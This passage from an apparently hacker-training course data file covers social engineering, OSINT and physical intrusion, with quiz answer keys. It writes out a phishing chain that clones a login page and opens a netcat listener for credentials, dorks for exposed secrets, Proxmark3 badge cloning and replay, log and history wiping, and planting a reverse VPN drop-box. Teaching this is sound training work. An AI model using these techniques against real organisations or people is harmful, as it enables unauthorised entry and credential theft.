                  question: "Which part of the 'Reason-Request-Urgency' framework creates the reason for the call?",
                  options: [
                    'The hook / request',
                    'The role and reason',
                    'The deadline',
                    'The background noise',
                  ],
                  correctIndex: 1,
                  explanation: 'The role/reason justifies why you are calling.',
                },
              ],
            },
            {
              title: 'Defensive Counter-Measures',
              instruction:
                `To train like a hacker is to know how the enemy thinks, and how to stop them. As an Qyvora operative, you must be able to train others to spot the subtle 'glitches' in a social engineering attack.

**1. Technical Verification:**
\`\`\`bash
# Train users to hover over every link to see the real URL
# Link: http://<target_ip>/verify
# Actual: http://<attacker_ip>/log?user=123
\`\`\`

**2. Implementing 'Out-of-Band' Auth:**
Never trust a single channel. If someone calls asking for a password, verify their identity via an internal chat or a separate email.

**3. Auditing SPF/DMARC Policies:**
\`\`\`bash
# Ensure the domain policy is set to 'Reject' (p=reject)
dig _dmarc.<target_ip> TXT | grep "p=reject"
\`\`\`

**4. Email Sandboxing:**
Using automated tools to open links and attachments in a secure 'bubble' before they reach the user.

**5. Password Manager Enforcement:**
If users use password managers, they are less likely to type their password into a phishing site (because the manager won't recognize the fake domain).

**6. Reporting Procedures:**
Establish a 'One-Click' reporting system where users can flag suspicious emails directly to the Qyvora security team.

*Final Insight:* Social engineering is the only attack that works on every platform. Whether it's Linux, Windows, or Cloud, the human is always the weakest link. Congratulations on completing this unit of the Qyvora Operative program.

**Mini-Challenge: Build a Phishing Simulation**

Design a complete phishing scenario from reconnaissance to payload delivery:

\`\`\`bash
# Step 1: Find an employee's email address using OSINT
# Step 2: Check if the target domain is vulnerable to spoofing
dig <target_domain> TXT | grep "v=spf1"
# Step 3: Find a relevant pretext from recent company news
# Step 4: Clone the target's login page
httrack "http://<target_ip>/login" -O "./clone"
# Step 5: Write the email subject and body using urgency + authority
# Step 6: Deploy a Netcat listener to capture credentials
nc -lvnp 80
\`\`\`

Document your scenario with a diagram of the attack chain. What countermeasure would stop each step?`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-129',
                  question: 'In the example, hovering over a link showing http://<attacker>/log instead of the expected domain is a sign of:',
                  options: [
                    'A phishing link that users should report',
                    'A trusted site',
                    'An encrypted connection',
                    'A DNS misconfiguration',
                  ],
                  correctIndex: 0,
                  explanation: 'Hovering reveals mismatched/real URLs that indicate phishing.',
                },
                {
                  id: 'bcq-130',
                  question: 'Why do password managers help defend against phishing?',
                  options: [
                    "They won't autofill credentials on a fake domain the manager doesn't recognize",
                    'They encrypt all traffic',
                    'They block all emails',
                    'They disable JavaScript',
                  ],
                  correctIndex: 0,
                  explanation: 'Because password managers only autofill on recognized, legitimate domains.',
                },
              ],
            },
          ],
        },
        {
          id: 'room2',
          title: 'OSINT Fundamentals',
          overview:
            "Before you ever touch a keyboard on a target system, you must know it better than its own owners. Open Source Intelligence (OSINT) is the art of gathering the pieces of a puzzle from the public domain. In this room, you will learn to use the internet as your primary reconnaissance tool, harvesting data from search engines, social media, and hidden databases to build a complete profile of the Qyvora target.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'Google Dorking: The Search Operator',
              instruction:
                `Google is more than a search engine; it is a massive, indexed database of the world's misconfigurations. To train like a hacker is to use 'Dorks', advanced search operators, to find information that was never meant to be public.

**Essential Dorking Drills:**
\`\`\`bash
# Find all subdomains and pages on the target
site:<target_domain>

# Search for sensitive file types (Config, DB, Keys)
site:<target_domain> filetype:sql OR filetype:env OR filetype:key

# Identify 'Index Of' pages (Exposed directory listings)
site:<target_domain> intitle:"index of"
\`\`\`

**Advanced Data Mining:**
\`\`\`bash
# Locate login pages or administrative panels
site:<target_domain> inurl:login OR inurl:admin

# Find files containing specific 'Internal' strings
site:<target_domain> "confidential" OR "internal use only"

# Search for publicly indexed backup files
site:<target_domain> filetype:bak OR filetype:old OR filetype:swp
\`\`\`

**Identifying Technology Stacks:**
\`\`\`bash
# Search for specific CMS or framework paths
site:<target_domain> inurl:/wp-content/ OR inurl:/node_modules/

# Look for default error pages that reveal server info
site:<target_domain> "Apache2 Ubuntu Default Page"
\`\`\`

**Operative Research:**
\`\`\`bash
# Search Pastebin and other dump sites for the target domain
site:<paste_site> "<target_ip>"

# Look for employee names associated with the domain
site:<target_domain> "email" "contact"
\`\`\`

**GHDB Integration:**
The Google Hacking Database (GHDB) is your library of pre-built dorks.
\`\`\`bash
# Example Dork for finding sensitive PHP info pages
# inurl:phpinfo.php "PHP Version"
\`\`\`

**Cleaning Your Own Tracks:**
\`\`\`bash
# Search for your own name or handle to see your public footprint
"HackerTrainee" site:<code_repo_site>
\`\`\`

*Operative Insight:* Google Dorking is passive reconnaissance. The target has no idea you are searching for them because you are talking to Google's servers, not theirs. This is the ultimate 'Invisible' recon.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-131',
                  question: 'Which Google operator restricts results to a single domain?',
                  options: [
                    'site:<domain>',
                    'filetype:sql',
                    'intitle:index of',
                    'inurl:admin',
                  ],
                  correctIndex: 0,
                  explanation: 'site: limits results to the specified domain.',
                },
                {
                  id: 'bcq-132',
                  question: "Why is Google Dorking considered 'invisible' reconnaissance?",
                  options: [
                    "You query Google's servers, not the target's, so the target never sees the requests",
                    'It uses TOR network',
                    'It is encrypted end-to-end',
                    'It deletes all logs',
                  ],
                  correctIndex: 0,
                  explanation: 'Because the queries hit Google, the target has no idea it is being researched.',
                },
              ],
            },
            {
              title: 'Automated OSINT: The Harvester & Shodan',
              instruction:
                `Manually searching is for surgical strikes; automation is for total theater awareness. Qyvora operatives use powerful engines to aggregate data from hundreds of sources simultaneously, mapping out an organization's entire digital footprint in seconds.

**1. Aggregating Emails & Subdomains:**
\`\`\`bash
# Use 'theHarvester' to find emails, names, and IPs
theHarvester -d <target_ip> -l 500 -b google,bing,crtsh

# Extract only the discovered email addresses to a file
theHarvester -d <target_ip> -b all | grep "@" | sort -u > emails.txt
\`\`\`

**2. Shodan: The Search Engine for Things:**
Shodan scans the entire internet every day, indexing every open port and service.
\`\`\`bash
# Find all Qyvora-owned assets indexed by Shodan
shodan search org:"Qyvora Corp"

# Identify specific vulnerable services (e.g., old SSH)
shodan search "port:22 product:OpenSSH version:7.2"
\`\`\`

**3. Interrogating IP Metadata:**
\`\`\`bash
# Get detailed host info including location and vulnerabilities
shodan host <target_ip>

# See which ports are 'trending' in a specific organization
shodan stats org:"Qyvora" port
\`\`\`

**4. Recon-ng: The Modular Framework:**
\`\`\`bash
# Start the recon-ng shell
recon-ng

# Install and use a module to find hosts from a domain
marketplace install recon/domains-hosts/hackertarget
modules load recon/domains-hosts/hackertarget
options set SOURCE <target_ip>
run
\`\`\`

**5. Certificate Transparency (CRT.sh):**
\`\`\`bash
# Find subdomains by searching public SSL certificate logs
curl -s "https://crt.sh/?q=<target_ip>&output=json" | jq -r '.[].name_value' | sort -u
\`\`\`

**6. WHOIS & Infrastructure Ownership:**
\`\`\`bash
# Identify the registrar and nameservers for a domain
whois <target_ip>

# Find other domains hosted on the same IP (Shared hosting check)
dig +short <target_ip> | xargs -I {} curl -s "https://api.hacker<target_site>/reverseiplookup/?q={}"
\`\`\`

*Hacker's Strategy:* Shodan is your 'Time Machine.' It shows you what was open yesterday, even if the target has closed the port today. Use it to find 'Shadow IT' that the security team forgot about.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-133',
                  question: 'Which tool aggregates emails, names, and subdomains from multiple public sources?',
                  options: [
                    'theHarvester',
                    'nikto',
                    'gobuster',
                    'sqlmap',
                  ],
                  correctIndex: 0,
                  explanation: 'theHarvester collects emails, names, and subdomains.',
                },
                {
                  id: 'bcq-134',
                  question: "How does Shodan act as a 'time machine' for reconnaissance?",
                  options: [
                    'It indexes the internet daily, showing ports that were open yesterday even if closed today',
                    'It caches deleted files',
                    'It stores login passwords',
                    'It scans only your local network',
                  ],
                  correctIndex: 0,
                  explanation: "Shodan's historical scans reveal past exposure, useful for finding forgotten 'shadow IT'.",
                },
              ],
            },
            {
              title: 'Social Media OSINT & Human Mapping',
              instruction:
                `An organization isn't just servers; it's people. To train like a hacker is to build a 'Social Graph' of the target. By analyzing LinkedIn, X (Twitter), and GitHub, an Qyvora operative can find the right person to target for a phishing or vishing attack.

**1. Mapping the Org Chart via LinkedIn:**
\`\`\`bash
# Use a specific Dork to find decision makers
site:<social_professional_site>/in "Qyvora" "Director" OR "VP"

# Identify the IT and Security staff
site:<social_professional_site>/in "Qyvora" "Security Analyst" OR "SysAdmin"
\`\`\`

**2. Building Naming Convention Lists:**
\`\`\`bash
# If you find 'j.smith@<target_ip>', the pattern is 'first_initial.last'
# Construct a list for a new name: 'Alice Cooper'
echo "a.cooper@<target_ip>" >> wordlist.txt
\`\`\`

**3. GitHub Recon: Searching for Leaks:**
Developers often accidentally commit API keys or passwords.
\`\`\`bash
# Search GitHub for the target's internal domain
site:<code_repo_site> "<target_ip>" "password"

# Search for hardcoded internal API endpoints
site:<code_repo_site> "<target_ip>" "api_key"
\`\`\`

**4. Identifying Technology via Job Posts:**
\`\`\`bash
# Search job boards to see what the target is hiring for
site:<job_site> "Qyvora" "AWS" "Kubernetes"
# (This tells you they use AWS and K8s!)
\`\`\`

**5. Tracking Visual Clues (The 'Badge' Photo):**
Operatives look for employee photos that accidentally show badges or internal office layouts.
\`\`\`bash
# Use Google Image search to find office photos
site:<social_media_site> "Qyvora" "office"
\`\`\`

**6. Passive DNS History:**
\`\`\`bash
# See where the domain pointed in the past (Find old servers)
curl -s "https://api.hacker<target_site>/reversedns/?q=<target_ip>"
\`\`\`

*Operative Drill:* Find a public GitHub repo for a large project. Can you find any 'TODO' comments in the code that mention security issues? These are often the 'First Domino' in an Qyvora engagement.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-135',
                  question: 'What does \'site:github.com "<domain>" "password"\' search for?',
                  options: [
                    "Accidentally committed passwords or secrets in public repos on the target's domain",
                    "The target's employee photos",
                    'Job postings',
                    'DNS records',
                  ],
                  correctIndex: 0,
                  explanation: 'It hunts for leaked credentials or API keys in public code repositories.',
                },
                {
                  id: 'bcq-136',
                  question: "If you find 'j.smith@<domain>', the pattern 'first_initial.last' lets you derive which other addresses?",
                  options: [
                    "Other employees' emails using the same convention",
                    "The server's IP",
                    'The admin password',
                    'The database schema',
                  ],
                  correctIndex: 0,
                  explanation: 'Naming conventions let you build wordlists for other employee emails.',
                },
              ],
            },
            {
              title: 'Operational Security (OPSEC): Staying Invisible',
              instruction:
                `Reconnaissance is a two-way street. If you are not careful, you will leave your own OSINT trail for the target to find. To become a hacker is to master OPSEC, ensuring your training remains anonymous and your identity stays protected.

**1. Masking Your IP Address:**
\`\`\`bash
# Use TOR to run a command anonymously
torify curl http://<target_ip>

# Verify your 'Public' IP is different from your real one
curl https://<check_ip_site>
\`\`\`

**2. Managing Digital Fingerprints:**
\`\`\`bash
# Use a custom 'User-Agent' that matches a common browser
curl -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)" http://<target_ip>
\`\`\`

**3. Cleaning Local Metadata:**
\`\`\`bash
# Remove all metadata from your own screenshots before uploading
exiftool -all= engagement_screenshot.webp
\`\`\`

**4. Secure Communication:**
Always use encrypted channels (Signal, PGP, ProtonMail) when discussing engagement details with your Qyvora team.

**5. Disposable Personas (Sock Puppets):**
Create 'Burner' accounts for social media research. Never use your real identity, phone number, or photo.

**6. Clearing Environment Trails:**
\`\`\`bash
# Unset your target variables when finished
unset TARGET_IP
unset HS_API_KEY

# Clear your command history for the session
history -c
\`\`\`

*Final Training Insight:* OSINT is the foundation of everything that follows. A well-researched engagement takes 5 minutes; a poorly researched one takes 5 days. You have now mastered the art of the 'Invisible Operative.' Congratulations on completing Phase 5.

**Final Challenge: Full OSINT Profile**

Conduct a complete OSINT assessment against a target domain using only the command line:

\`\`\`bash
# 1. DNS recon - map all subdomains and mail servers
dig <target_domain> ANY +noall +answer
# 2. WHOIS - identify registrar and nameservers
whois <target_domain> | grep -E "Registrar|Name Server"
# 3. Certificate transparency - find subdomains
curl -s "https://crt.sh/?q=<target_domain>&output=json" | jq -r '.[].name_value'
# 4. Web tech fingerprinting
whatweb http://<target_ip>
# 5. Employee discovery via Google Dorking
# site:linkedin.com/in "<target_domain>" || site:github.com "<target_domain>"
# 6. OPSEC - clear your traces
unset TARGET_DOMAIN && history -c
\`\`\`

Compile your findings into a single \`OSINT_PROFILE.txt\` file organized by category (Infrastructure, People, Technology, Leaks). This is your blueprint for the entire engagement.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-137',
                  question: 'Which command routes a web request through the TOR anonymity network?',
                  options: [
                    'torify curl http://<target>',
                    'curl -k <target>',
                    'nmap -sT <target>',
                    'wget -O <target>',
                  ],
                  correctIndex: 0,
                  explanation: 'torify runs a command through the TOR network to mask your IP.',
                },
                {
                  id: 'bcq-138',
                  question: 'Which command removes all metadata from your own screenshots before uploading them?',
                  options: [
                    'exiftool -all= file.webp',
                    'chmod +x file.webp',
                    'history -c',
                    'unset TARGET_IP',
                  ],
                  correctIndex: 0,
                  explanation: 'exiftool -all= strips all metadata from an image.',
                },
              ],
            },
          ],
        },
        {
          id: 'room3',
          title: 'Physical Security',
          overview:
            "Physical access is the ultimate bypass. All the digital firewalls in the world are useless if an Qyvora operative can simply walk into the server room and plug in a USB. In this room, you will learn the techniques of physical intrusion, from tailgating and badge cloning to the art of the social engineer's 'walk-through.' To become a hacker is to understand that the lock on the door is just another protocol to be cracked.",
          estimatedMinutes: 30,
          steps: [
            {
              title: 'Tailgating & Physical Reconnaissance',
              instruction:
                `To train like a hacker is to observe the 'Human Flow' of a building. Physical reconnaissance is the process of identifying entry points, guard patterns, and employee habits to find the moment of maximum vulnerability.

**The Operative's Recon Checklist:**
- **Entry Points:** Main lobbies, loading docks, fire exits, and smoking areas.
- **Guard Rotations:** When do shifts change? Is there a gap in surveillance?
- **Badging Culture:** Do employees challenge people without badges?
- **Device Exposure:** Are there public-facing network jacks in the lobby?

**Analyzing Physical Metadata:**
\`\`\`bash
# Identify the manufacturer of a security camera from its MAC address
# (Found via Wi-Fi sniffing in the lobby)
# MAC: 00:1A:E8 -> Manufacturer: Hikvision
\`\`\`

**Simulating a Badge Inspection:**
\`\`\`bash
# Create a high-resolution template for a fake Qyvora employee ID
# Tools: Photoshop/GIMP (Graphic design skills are a hacker's asset)
\`\`\`

**Identifying Building Infrastructure:**
\`\`\`bash
# Search building permit records to find floor plans and server room locations
site:<gov_site> "Qyvora Corp" "Floor Plan"
\`\`\`

**Interrogating Access Control Hardware:**
\`\`\`bash
# Identify the model of an RFID reader by searching its FCC ID
# (Usually printed on the bottom or back of the device)
site:<fcc_database_site> "HID Global"
\`\`\`

**Monitoring Environmental Signals:**
\`\`\`bash
# Sniff for Bluetooth devices in the lobby to identify employee phone types
hcitool scan
\`\`\`

**Visual Surveillance Drills:**
\`\`\`bash
# Use long-range optics to capture 'Shoulder Surfing' photos of employee badges
# (For recreating the badge layout and company logo)
\`\`\`

*Operative Drill:* You are sitting in the target's lobby. You see an employee walk in with two cups of coffee and a laptop bag. How do you use the **Reciprocity** or **Liking** principle to get them to hold the door for you?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-139',
                  question: "What is 'tailgating' in the physical security context?",
                  options: [
                    'Following an authorized person through a secured door without proper credentials',
                    "Tracking a server's network traffic",
                    "Scanning an employee's RFID card over the internet",
                    'Photographing a building from a car',
                  ],
                  correctIndex: 0,
                  explanation: 'Tailgating is entering by following an authorized person through a secured door.',
                },
                {
                  id: 'bcq-140',
                  question: 'During physical reconnaissance, which of these is a key observation recorded by the operative?',
                  options: [
                    'Guard rotation patterns and gaps in surveillance',
                    "The target's DNS records",
                    'The web server version',
                    'The database schema',
                  ],
                  correctIndex: 0,
                  explanation: 'Observing guard rotations and surveillance gaps identifies the moment of maximum vulnerability.',
                },
              ],
            },
            {
              title: 'RFID Mastery & Badge Cloning',
              instruction:
                `Most modern offices use RFID badges for access. To become an Qyvora operative, you must master the tools that allow you to read, clone, and replay these credentials. If you have the card's data, you have the building's keys.

**1. Identifying RFID Frequencies:**
- **Low Frequency (125 kHz):** HID Prox, Indala. (Older, easy to clone).
- **High Frequency (13.56 MHz):** MiFare, iClass, Desfire. (Newer, encrypted).

**2. Proxmark3: The Operative's Multi-Tool:**
\`\`\`bash
# Start the Proxmark3 client
pm3

# Read an HID Prox (125kHz) card data
lf hid read

# Clone the captured data to a blank card (T5577)
lf hid clone --raw 2006f1a23b
\`\`\`

**3. Advanced HF Manipulation:**
\`\`\`bash
# Perform a 'Snoop' attack to capture the handshake between card and reader
hf mf snoop

# Attempt to crack a MiFare Classic 1K card using the 'DarkSide' attack
hf mf hardnested --key a --num 0 --target f
\`\`\`

**4. Long-Range RFID Harvesting:**
Operatives use 'High-Gain' antennas hidden in bags to read cards from several feet away.
\`\`\`bash
# Run a continuous read loop in a crowded hallway
pm3 -c "lf hid watch"
\`\`\`

**5. Simulating a 'Replay' Attack:**
\`\`\`bash
# Simulate a captured credential against a reader without a physical card
pm3 -c "lf hid sim --raw 2006f1a23b"
\`\`\`

**6. Badge Data Analysis:**
\`\`\`bash
# Identify the 'Facility Code' and 'Card Number' from raw bits
# Raw: 2006f1a23b -> FC: 120, CN: 4567
\`\`\`

*Hacker's Strategy:* The best time to clone a badge is in a crowded elevator or a coffee shop line. A Proxmark3 hidden in a laptop sleeve can capture a 'Read' in less than a second.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-141',
                  question: 'Which frequency (125 kHz) badges like HID Prox are described as older and easy to clone?',
                  options: [
                    'Low Frequency (125 kHz)',
                    'High Frequency (13.56 MHz)',
                    'Ultra-High Frequency (900 MHz)',
                    'Microwave (2.4 GHz)',
                  ],
                  correctIndex: 0,
                  explanation: 'Low-frequency HID Prox/Indala cards are older and easy to clone.',
                },
                {
                  id: 'bcq-142',
                  question: 'Which Proxmark3 command clones captured low-frequency card data to a blank T5577 card?',
                  options: [
                    'lf hid clone --raw <data>',
                    'hf mf snoop',
                    'lf hid watch',
                    "pm3 -c 'lf hid sim'",
                  ],
                  correctIndex: 0,
                  explanation: 'lf hid clone writes the captured raw data to a blank low-frequency card.',
                },
              ],
            },
            {
              title: 'Dumpster Diving & Data Reconstruction',
              instruction:
                `One person's trash is an Qyvora operative's treasure. Dumpster diving provides a wealth of OSINT and technical data that can be used to build a pretext, find credentials, or map internal systems. Information is only 'deleted' when it is destroyed.

**High-Value Trash Targets:**
- **Unshredded Documents:** Org charts, meeting notes, project plans.
- **Internal Directories:** Phone lists, room numbers, department codes.
- **Hardware Waste:** Discarded hard drives, USBs, and routers.
- **Technical Manuals:** Reveal specific hardware models and versions.

**1. Reconstructing Shredded Evidence:**
Operatives use software to scan and 'un-shred' documents that were only strip-shredded.

**2. Extracting Data from 'Dead' Hardware:**
\`\`\`bash
# Mount a recovered drive and search for 'confidential' files
mount /dev/sdb1 /mnt/trash_drive
grep -r "password" /mnt/trash_drive
\`\`\`

**3. Recovering Deleted Files (Forensics):**
\`\`\`bash
# Use 'photorec' to recover deleted images or docs from a discarded SD card
sudo photorec /dev/sdb
\`\`\`

**4. Interrogating Recovered Configs:**
\`\`\`bash
# Extract the configuration from a discarded router to find target IPs
cat config.bak | grep "interface" -A 5
\`\`\`

**5. Building a 'Human Profile' from Trash:**
Identify employee names and birthdays from discarded 'Happy Birthday' cards or cake boxes, perfect for password guessing.

**6. Analyzing Post-it Note Residue:**
Checking discarded monitors or keyboards for the 'imprint' of a password written on a sticky note.

*Operative Drill:* You find a discarded network diagram that was only torn in half. What is the first thing you look for on that diagram to help your **Phase 3 (Networking)** engagement?`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-143',
                  question: 'Which tool recovers deleted files from a discarded SD card or drive?',
                  options: [
                    'photorec',
                    'nmap',
                    'sqlmap',
                    'cewl',
                  ],
                  correctIndex: 0,
                  explanation: 'photorec recovers deleted images and documents from discarded media.',
                },
                {
                  id: 'bcq-144',
                  question: 'Why is a discarded network diagram valuable for your Phase 3 (Networking) engagement?',
                  options: [
                    'It maps internal IPs, subnets, and devices to target',
                    "It lists employees' passwords",
                    "It contains the CEO's email",
                    'It is needed for a phishing pretext',
                  ],
                  correctIndex: 0,
                  explanation: 'A network diagram reveals internal IPs, subnets, and devices worth scanning.',
                },
              ],
            },
            {
              title: 'OPSEC for Physical Engagements',
              instruction:
                `In a physical engagement, your most important tool is your mind. If you are caught, no command line can save you. To train like a hacker is to master the 'Invisible Presence,' blending into the environment so perfectly that you are forgotten the moment you leave the room.

**1. Managing Your 'Story' (OPSEC):**
- **The Uniform:** Wear what they wear. (Business casual, high-vis vest, or generic IT t-shirt).
- **The Prop:** Carry a clipboard, a ladder, or a box of donuts.
- **The Exit Strategy:** Know where the stairs are before you enter the floor.

**2. Digital OPSEC in the Field:**
\`\`\`bash
# Disable Wi-Fi and Bluetooth on your own devices to avoid being tracked
sudo rfkill block all

# Ensure your 'Physical Toolkit' (Proxmark, Rubber Ducky) is encrypted
# (Protecting your own tools from counter-forensics!)
\`\`\`

**3. Cleaning Your Physical Trail:**
- **No Fingerprints:** Wear thin gloves or use generic surfaces.
- **No Visuals:** Avoid looking directly at cameras.
- **No Evidence:** Never leave your own trash or notes behind.

**4. Implementing the 'Authorisation' Buffer:**
Always carry a 'Get Out of Jail Free' card, the signed authorization letter from the Qyvora client. If challenged, stay calm and present the letter.

**5. Post-Engagement Sanitization:**
\`\`\`bash
# Wipe the logs of any 'Drop-Box' you left behind on the network
rm -rf /var/log/qyvora_persistence.log

# Overwrite free space on your field laptop
dd if=/dev/zero of=/tmp/wipe.tmp bs=1M; rm /tmp/wipe.tmp
\`\`\`

**6. Tactical Communication:**
Use silent signals or coded messages with your team if they are monitoring your 'Body-Cam' or audio feed.

*Final Training Insight:* Physical security is the bridge between the digital and the real world. By mastering these techniques, you have become a 'Full-Stack Operative,' capable of compromising a target from the sidewalk to the database. Congratulations on completing the Hacker Protocol Bootcamp.

**Capstone Challenge: The Full Physical Engagement**

Plan a complete physical penetration test from reconnaissance to exit:

\`\`\`bash
# Phase 1: Reconnaissance (Remote)
# - Google Maps the target facility for entry/exit points
# - LinkedIn to identify employees and their roles
# - Shodan/search for publicly exposed building management systems

# Phase 2: Approach
# - Identify the badge type (125kHz HID? 13.56MHz MiFare?) from lobby observations
# - Capture badge data with proxmark from a distance
# - Clone to a blank card

# Phase 3: Entry
# - Tailgating strategy: coffee + laptop bag + "Forgot my badge" pretext
# - If challenged: Present authorization letter

# Phase 4: On-Site Operations
# - Plant a Raspberry Pi Zero configured as a reverse VPN bridge
# - Document server room layout, rack labels, and network drops

# Phase 5: Exfiltration & Cleanup
# - Retrieve any planted devices or confirm they've been destroyed
# - Wipe all logs from your field laptop
dd if=/dev/zero of=/tmp/wipe bs=1M; rm /tmp/wipe
# - Review building CCTV blind spots, were you captured?
\`\`\`

Write a one-page engagement plan and identify the three most likely points of failure in your scenario. This is your final exercise as an Qyvora operative.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-145',
                  question: 'What is the purpose of wearing a clipboard, ladder, or box of donuts during a physical engagement?',
                  options: [
                    "To act as a credible 'prop' that makes you blend in and appear authorized",
                    'To hide your face from cameras',
                    'To carry extra batteries',
                    'To signal your teammates',
                  ],
                  correctIndex: 0,
                  explanation: 'A convincing prop supports your cover story and reduces suspicion.',
                },
                {
                  id: 'bcq-146',
                  question: "Why should a physical operative run 'rfkill block all' on their own device in the field?",
                  options: [
                    'To disable Wi-Fi/Bluetooth and avoid being tracked or beaconed',
                    'To free up CPU',
                    'To block incoming calls',
                    'To encrypt their files',
                  ],
                  correctIndex: 0,
                  explanation: 'Disabling radios avoids tracking and beaconing that could give away your position.',
                },
              ],
            },
          ],
        },
      ],
    },

  ],
};

